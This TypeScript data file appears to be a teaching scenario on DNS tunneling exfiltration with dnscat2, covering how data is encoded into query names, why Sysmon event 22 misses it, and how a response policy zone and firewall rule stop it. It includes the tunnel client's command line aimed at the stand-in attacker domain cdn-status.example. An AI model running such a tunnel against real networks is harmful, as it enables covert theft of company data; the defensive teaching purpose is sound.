import type { RawScenarioStepGuideData } from '@/modules/scenarios/contracts';
import type { AttackScenario } from '../types';
import { DNS_TUNNELING_TELEMETRY } from './telemetry';

export const scenario: AttackScenario = {
  id: 'dns-tunneling-exfil',
  ownEventTexts: true,
  affectedHost: { name: 'WKSTN-FIN-14', address: '10.10.44.14', os: 'Windows 11 workstation', kind: 'Target Workstation' },
  code: 'T1071.004',
  name: 'DNS Tunneling: A File Leaves in the Names of 500 Questions',
  shortSubtitle: 'dnscat2 0.07 on Windows · hexadecimal labels, TXT answers · Sysmon, Zeek and a response policy zone',
  category: 'NETWORK_WEB',
  severity: 'HIGH',
  primaryMitrePhase: 6,
  overview:
    'A company blocks direct web access from its workstations. Asking the company resolver for a name still works everywhere. DNS tunneling uses this. A program writes data into the front part of a name, and the resolver carries the question to the name server of the attacker. The answer brings commands back. This scenario follows the public tool dnscat2 on one workstation: how bytes become a name, why Sysmon event 22 misses it, how a file of 42,992 bytes leaves in 500 questions, and how a response policy zone and one firewall rule close the way. How the tool reached the workstation is not covered.',
  specs: [
    { term: 'TOOL', value: 'dnscat2 0.07, public source code, encrypted by default' },
    { term: 'NAME LIMITS', value: 'RFC 1035: 63 octets per label, 255 octets per name' },
    { term: 'CAPACITY HERE', value: '86 bytes of data in a name of 228 characters below cdn-status.example' },
    { term: 'HOST EVIDENCE', value: 'Sysmon events 1 and 3. Event 22 misses programs with their own DNS code' },
    { term: 'NETWORK EVIDENCE', value: 'Zeek dns.log: many different, long names below one domain' },
    { term: 'REPAIR', value: 'Response policy zone, and port 53 to the internet only for the resolver' },
  ],
  nodes: [
    {
      id: 'attacker_ns', label: 'Name server 198.51.100.77', sublabel: 'dnscat2 server', role: 'attacker', x: 88, y: 30,
      details: {
        osOrType: 'Name server that is responsible for cdn-status.example', pidOrPort: 'Port 53, UDP', privilege: 'Owner of the domain',
        artifacts: ['Receives every question for a name below its domain', 'Decrypts the labels and puts the file together', 'Answers with TXT records that contain commands'],
        description: 'It never contacts the company. It waits for questions and answers them.',
      },
    },
    {
      id: 'resolver', label: 'DNS-INT-01', sublabel: '10.10.2.53 · company resolver', role: 'dns_resolver', x: 52, y: 30,
      details: {
        osOrType: 'Linux server with BIND 9.18', pidOrPort: 'Port 53, UDP and TCP', privilege: 'May ask name servers on the internet',
        artifacts: ['Answers every computer of the company', 'Passes unknown names on to the responsible name server', 'From step 4 on: response policy zone rpz.corp.example'],
        description: 'Carries the questions of the client to the outside. It is the only computer that talks to the attacker.',
      },
    },
    {
      id: 'workstation', label: 'WKSTN-FIN-14', sublabel: '10.10.44.14 · finance', role: 'victim_host', x: 10, y: 30,
      details: {
        osOrType: 'Windows 11 workstation of j.meyer', pidOrPort: 'Uses the resolver 10.10.2.53', privilege: 'Normal user. Direct web access is blocked, direct port 53 is open until step 4',
        artifacts: ['C:\\Finance\\payments-q4.csv, 42,992 bytes', 'C:\\Users\\j.meyer\\AppData\\Local\\Temp\\dnscat2.exe', 'Sysmon with events 1, 3 and 22 enabled'],
        description: 'The computer on which the tunnel client runs. Its normal programs ask for names through Windows.',
      },
    },
    {
      id: 'client_proc', label: 'dnscat2.exe, PID 6120', sublabel: 'Tunnel client', role: 'process', x: 30, y: 30,
      details: {
        osOrType: 'dnscat2 0.07, client for Windows', pidOrPort: 'PID 6120, UDP source port 53412', privilege: 'Account CORP\\j.meyer, medium integrity',
        artifacts: ['Option --dns domain=cdn-status.example,type=TXT', 'Own DNS packets, sent through its own UDP socket', 'Plain file content and session keys in its memory'],
        description: 'Builds the names, sends the questions and carries out the commands that arrive in the answers.',
      },
    },
    {
      id: 'edge_fw', label: 'FW-EDGE-01', sublabel: 'Firewall at the internet link', role: 'server', x: 72, y: 72,
      details: {
        osOrType: 'Linux firewall', pidOrPort: 'Rules for outbound traffic', privilege: 'Between the company and the internet',
        artifacts: ['Allows DNS-INT-01 to use port 53 to the internet', 'Until step 4: port 53 is also open for all other computers', 'From step 4 on: drops port 53 and port 853 of all other computers', 'Log prefix DNS-DENY'],
        description: 'Blocks direct web access from the beginning. From step 4 on no computer can go around the resolver and its rules.',
      },
    },
    {
      id: 'sensors', label: 'Sysmon, Zeek, SIEM', sublabel: 'Host log and network sensor', role: 'firewall_siem', x: 40, y: 72,
      details: {
        osOrType: 'Sysmon on the workstation, Zeek in front of the resolver and at the internet link', pidOrPort: 'Sysmon events, dns.log, conn.log', privilege: 'Read only',
        artifacts: ['Event 3: dnscat2.exe talks to port 53', 'dns.log: 500 names of 228 characters below one domain', 'No event 22 for these names'],
        description: 'Each source shows one part. Together they name the program, the computer and the domain.',
      },
    },
  ],
  processTree: [
    {
      pid: 4320, ppid: 1012, name: 'userinit.exe', commandLine: 'C:\\Windows\\System32\\userinit.exe', user: 'CORP\\j.meyer', integrity: 'Medium', status: 'normal', activeFromStage: 1,
      apiCalls: ['Starts the desktop after the logon and then ends'],
    },
    {
      pid: 4408, ppid: 4320, name: 'explorer.exe', commandLine: 'C:\\Windows\\explorer.exe', user: 'CORP\\j.meyer', integrity: 'Medium', status: 'normal', activeFromStage: 1,
      apiCalls: ['Desktop of the user, from which the programs below were started'],
    },
    {
      pid: 6120, ppid: 4408, name: 'dnscat2.exe (tunnel client)', commandLine: 'dnscat2.exe --dns domain=cdn-status.example,type=TXT', user: 'CORP\\j.meyer', integrity: 'Medium', status: 'malicious', activeFromStage: 1,
      apiCalls: [
        'DnsQueryConfig() reads the address of the resolver from the Windows settings',
        'encryptor_encrypt_buffer() encrypts the packet, then each byte is written as two hexadecimal characters',
        'sendto() sends the finished DNS packet to 10.10.2.53, port 53. DnsQuery is never called',
      ],
      memoryBlocks: [
        {
          address: '0x000000000295A048', section: 'Heap · outgoing_buffer of the command session', permissions: 'RW-', size: '64 KB', status: 'vulnerable',
          description: 'Beginning of the file payments-q4.csv in plain form. The client loads the whole file before it sends the first piece. Pieces that were sent stay here until the session ends (why it matters: this proves which data left, although the network record is encrypted).',
          hexPreview: '69 6E 76 6F 69 63 65 3B 73 75 70 70 6C 69 65 72  invoice;supplier',
        },
        {
          address: '0x00000000028F3C60', section: 'Heap · encryptor_t, field my_write_key', permissions: 'RW-', size: '4 KB', status: 'injected',
          description: 'First 16 of 32 bytes of the key that encrypts the packets of the client. The value is invented. Together with a network record it makes the names readable again (why it matters: the key exists only as long as the process runs).',
          hexPreview: 'B1 4E 07 9C D2 65 3A F8 11 C9 7E 50 A4 2B E6 83  .N...e:...~P.+..',
        },
        {
          address: '0x00000000028E1530', section: 'Heap · domain of the DNS driver', permissions: 'RW-', size: '4 KB', status: 'injected',
          description: 'Beginning of the text cdn-status.example, which the driver appends to every name (why it matters: the domain can be found here even when the command line was not recorded).',
          hexPreview: '63 64 6E 2D 73 74 61 74 75 73 2E 65 78 61 6D 70  cdn-status.examp',
        },
      ],
    },
    {
      pid: 7764, ppid: 4408, name: 'OUTLOOK.EXE (for comparison)', commandLine: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"', user: 'CORP\\j.meyer', integrity: 'Medium', status: 'normal', activeFromStage: 2,
      apiCalls: ['Asks for mail.corp.example through the Windows DNS functions, so Sysmon writes event 22'],
    },
  ],
  stages: [
    {
      index: 1, title: 'Bytes Become a Domain Name', subtitle: 'Encrypt, write as hexadecimal text, cut into labels',
      description: 'dnscat2.exe starts on WKSTN-FIN-14. After the key exchange it encrypts each message, writes it with the characters 0 to 9 and a to f, and sets a dot after 60 characters. The domain cdn-status.example stands at the end. The first question already has 167 characters.',
      mitreTacticPhase: 6, mitreTechniqueId: 'T1132.001', mitreTechniqueName: 'Data Encoding: Standard Encoding',
      activeNodeIds: ['workstation', 'client_proc', 'resolver'], compromisedNodeIds: ['client_proc', 'attacker_ns'],
      keySpecs: [
        { term: 'LIMITS', value: '63 octets per label, 255 octets per name (RFC 1035)' },
        { term: 'CODING', value: 'Two characters per byte, so half of the space is lost' },
        { term: 'LARGEST NAME', value: '60 + 60 + 60 + 26 characters and the domain, 228 in total' },
      ],
    },
    {
      index: 2, title: 'The Client Asks Without Windows', subtitle: 'Event 22 stays silent, event 3 does not',
      description: 'The client builds its own DNS packet and sends it to the company resolver. Sysmon event 22 sees only questions through the Windows functions, so it has no entry for these names. Event 3 names the process and port 53.',
      mitreTacticPhase: 6, mitreTechniqueId: 'T1071.004', mitreTechniqueName: 'Application Layer Protocol: DNS',
      activeNodeIds: ['workstation', 'client_proc', 'resolver', 'sensors'], compromisedNodeIds: ['client_proc', 'attacker_ns'],
      keySpecs: [
        { term: 'EVENT 22', value: 'Only for programs that use the DnsQuery functions' },
        { term: 'EVENT 3', value: 'dnscat2.exe to 10.10.2.53, UDP port 53. Disabled by default' },
        { term: 'COMPARISON', value: 'OUTLOOK.EXE asks through Windows and appears in event 22' },
      ],
    },
    {
      index: 3, title: 'A TXT Answer Asks for a File, 500 Names Carry It', subtitle: 'The resolver does the transport',
      description: 'DNS-INT-01 passes each new name on to 198.51.100.77. An answer brings the command DOWNLOAD. The client reads payments-q4.csv and sends it in 500 questions. Zeek records every name.',
      mitreTacticPhase: 7, mitreTechniqueId: 'T1041', mitreTechniqueName: 'Exfiltration Over C2 Channel',
      activeNodeIds: ['client_proc', 'resolver', 'attacker_ns', 'sensors'], compromisedNodeIds: ['client_proc', 'attacker_ns', 'workstation'],
      keySpecs: [
        { term: 'COMMAND', value: 'TXT answer with 104 hexadecimal characters' },
        { term: 'FILE', value: '42,992 bytes + 8 bytes header = 500 × 86 bytes' },
        { term: 'DETECTION', value: 'Different names per domain, their length, and the record type' },
      ],
    },
    {
      index: 4, title: 'The Resolver Refuses the Domain', subtitle: 'First save the memory, then close both ways',
      description: 'The responders save the memory of PID 6120. Then DNS-INT-01 answers all names below cdn-status.example with NXDOMAIN and no longer asks outside. FW-EDGE-01 drops DNS from every computer except the resolver.',
      mitreTacticPhase: 6, mitreTechniqueId: 'T1071.004', mitreTechniqueName: 'Application Layer Protocol: DNS',
      activeNodeIds: ['workstation', 'client_proc', 'resolver', 'edge_fw'], compromisedNodeIds: ['client_proc', 'attacker_ns'],
      keySpecs: [
        { term: 'POLICY ZONE', value: 'Two entries: the domain and *.cdn-status.example' },
        { term: 'OPTION', value: 'qname-wait-recurse no, otherwise the question still goes out' },
        { term: 'FIREWALL', value: 'Port 53 to the internet only for DNS-INT-01, port 853 closed' },
      ],
    },
  ],
  telemetry: DNS_TUNNELING_TELEMETRY,
};

export const stepGuide: RawScenarioStepGuideData = {
  scenarioId: 'dns-tunneling-exfil',
  briefing: {
    headline: 'DNS Tunneling: The Question Itself Is the Parcel',
    storyAnalogy:
      'A boat yard guards the drawing of its new boat. No parcel may leave. Only question cards go out, and a trusted messenger house carries them to any address. A helper lays a coded piece of the drawing on the front part of a card. The red end is the address of a stranger. The messenger reads only the address, delivers the card and brings it back with an answer. Card after card, the whole drawing leaves the yard.',
    plainSummary:
      'In this scenario (MITRE T1071.004, DNS tunneling) a program on a workstation hides data in the names of DNS questions, then the company resolver carries these questions to the name server of the attacker, and TXT records (answers that contain free text) bring commands back. DNS is the service that finds the address for a name, so almost every network lets these questions pass. Steps #1 to #3 show how a name is built, why one Windows log misses it, and how a file leaves in 500 questions. Step #4 closes the way with a response policy zone (a list of names that the resolver refuses) and a firewall rule. The memory section compares the encrypted names with the plain file in the memory of the client, PID 6120.',
    diagramTopologySummary:
      'Six nodes: the workstation WKSTN-FIN-14, its process dnscat2.exe with PID 6120, the company resolver DNS-INT-01, the firewall FW-EDGE-01, the name server 198.51.100.77 of the attacker, and the sensors Sysmon and Zeek.',
    documentedAdvisory:
      'Based on RFC 1035, the source code of dnscat2 0.07, the documentation of Sysmon, Zeek and BIND, CISA advisory AA24-249A and MITRE ATT&CK.',
  },
  steps: [
    {
      stepNumber: 1, mitreId: 'T1132.001', plainTitle: 'Bytes Become a Domain Name',
      storyAnalogy:
        'In the workshop the helper lays the drawing into a press. The plate comes down, and the boat turns into dark and light bars. The sheet is also cut, because the free field of a card takes only small pieces. The helper lays the three pieces on the card, right beside the red address.',
      simpleExplanation:
        'A domain name consists of parts with dots between them, called labels (in www.shop.example the labels are www, shop and example). The owner of a domain may invent any label in front of it. So a program can write its data there, as long as it uses permitted characters and keeps to the length limits. The name then looks strange, but it is a valid name, and the resolver passes it on like any other.',
      howItWorksInPractice:
        'dnscat2 first exchanges public keys. Then it encrypts each message (Salsa20 with session keys) and writes every byte as two hexadecimal characters (digits 0 to 9 and letters a to f). After 60 characters it sets a dot, which keeps each label below the limit of 63 octets in RFC 1035. The first question carries 73 bytes, among them the public key of the client. Its name has 167 characters. With the domain cdn-status.example the largest packet has 103 bytes. 17 of them are header, signature, counter and sequence numbers, so 86 bytes remain for data. That gives labels of 60, 60, 60 and 26 characters and a name of 228 characters.',
      diagramAlignment:
        'Step #1: arrow 1 leads from the workstation to the process dnscat2.exe. Arrow 2 leads from the process to DNS-INT-01 and carries the first long name.',
      detectionAndEvidence:
        'Sysmon event 1 shows the command line with the option --dns and the domain. Zeek dns.log shows the full name in the field query. A name with several labels of exactly 60 hexadecimal characters is typical for this tool. Other tunnel tools use other alphabets.',
    },
    {
      stepNumber: 2, mitreId: 'T1071.004', plainTitle: 'The Client Asks Without Windows',
      storyAnalogy:
        'At the entrance a guard keeps a register of all questions. A colleague shows a card at the desk, the guard pushes the red knob, and one flag goes up. Later the helper walks past the desk and lays a coded card straight into the blue tray. Two cards lie in the tray, but only one flag is up.',
      simpleExplanation:
        'Most programs do not build DNS questions themselves. They ask Windows, and Windows asks the resolver (the company server that finds the address for a name). A log that sits in Windows sees all of these questions. A program can also build the packet itself and send it directly to the resolver. Then the log in Windows notices nothing, but the network still sees the packet.',
      howItWorksInPractice:
        'Sysmon event 22 gets its data from the function DnsQuery in dnsapi.dll (the part of Windows that asks for names on behalf of other programs). dnscat2.exe only reads the address of the resolver from the Windows settings. It then sends finished UDP packets to 10.10.2.53, port 53. Event 22 therefore has no entry for the tunnel names, while OUTLOOK.EXE appears there with mail.corp.example. Sysmon event 3 (network connection) names PID 6120 and port 53, but not the name that was asked. This event is disabled by default.',
      diagramAlignment:
        'Step #2: arrow 3 leads from dnscat2.exe to the sensors, because event 3 reports the connection. Arrow 4 leads from the workstation to DNS-INT-01 and shows the normal way through Windows.',
      detectionAndEvidence:
        'Look in event 3 for programs other than svchost.exe that talk to port 53. Compare the names in Zeek dns.log with event 22 of the same computer. A name that exists only in the network log was asked by a program with its own DNS code. Browsers can also do this, so the program name decides.',
    },
    {
      stepNumber: 3, mitreId: 'T1041', plainTitle: 'A TXT Answer Asks for a File, 500 Names Carry It',
      storyAnalogy:
        'The stranger stands at the belt of the messenger house. The first card brings only a greeting. The stranger lays a red order on it: bring the drawing. The belt takes the card back. Soon every card carries a coded piece, and in the frame of the stranger the boat appears.',
      simpleExplanation:
        'The attacker cannot call the workstation, because the company blocks this. So the client asks again and again, about once per second. When the attacker wants something, the wish stands in the next answer (a TXT record, which may contain any text). The client then puts the file piece by piece into its next questions. No packet ever runs directly between the workstation and the attacker. The resolver carries everything.',
      howItWorksInPractice:
        'DNS-INT-01 has no stored answer for a new name and asks 198.51.100.77, the name server for cdn-status.example (the server that alone may answer for this domain). The TXT answer contains 104 hexadecimal characters (52 bytes), and in them the command DOWNLOAD with the path C:\\Finance\\payments-q4.csv. The client reads the 42,992 bytes, adds 8 bytes of command header and sends 43,000 bytes in 500 questions of 86 bytes. It does not wait a second between them, because each answer releases the next question. At 48 milliseconds per round trip this takes about 24 seconds.',
      diagramAlignment:
        'Step #3: arrow 5 leads from DNS-INT-01 to the name server of the attacker. Arrow 6 leads back with the command. Arrow 7 carries the file from dnscat2.exe to the resolver, and arrow 8 leads to the sensors, which count the names.',
      detectionAndEvidence:
        'In Zeek dns.log, count different names per domain and computer, and add the length of the names, the record type and the volume. A high entropy (a measure of how evenly characters are spread) is a weak sign: the hexadecimal text here has 3.90 bits per character, and the ordinary name e11290.dspg.akamaiedge.net has 3.80. False alarms are normal. Content delivery networks and reputation lookups of security products also produce many unusual names.',
    },
    {
      stepNumber: 4, mitreId: 'T1071.004', plainTitle: 'The Resolver Refuses the Domain',
      storyAnalogy:
        'A guard puts the red sign of the stranger on the list at the counter of the messenger house. The next coded card arrives. The messenger compares the red end with the list, returns a black cross and puts the card into a locked box. The blue tray stays empty.',
      simpleExplanation:
        'All questions pass the resolver, so it is the best place to stop them. It gets a list of names that it must not look up (a response policy zone, kept on the resolver itself). For such a name it says that the name does not exist. Until now the firewall also let computers ask servers on the internet directly. A new rule closes this way. The program on the workstation still has to be removed.',
      howItWorksInPractice:
        'First the memory of PID 6120 is saved, because the client ends its session after more than 20 questions without a valid answer and then clears its buffers. Then two entries go into the response policy zone (RPZ) of BIND: cdn-status.example CNAME . and *.cdn-status.example CNAME . (a CNAME to a single dot means NXDOMAIN). The option qname-wait-recurse no is important. By default BIND first asks outside and applies the policy afterwards, so the data in the name would still leave. FW-EDGE-01 lets only DNS-INT-01 use port 53 to the internet and closes port 853 (DNS over TLS). Browsers get a policy against DNS over HTTPS. The workstation is then isolated and rebuilt.',
      diagramAlignment:
        'Step #4: arrow 9 leads from DNS-INT-01 back to dnscat2.exe with NXDOMAIN. Arrow 10 leads from the workstation to FW-EDGE-01 and ends there.',
      detectionAndEvidence:
        'The BIND log category rpz names the client address and the full name for each refused question. The firewall log shows DNS-DENY for the direct test. To check the option, look at Zeek at the internet link: after the change no question for cdn-status.example may appear there. A policy zone stops only known domains, so the counting rule from step #3 stays active.',
    },
  ],
};
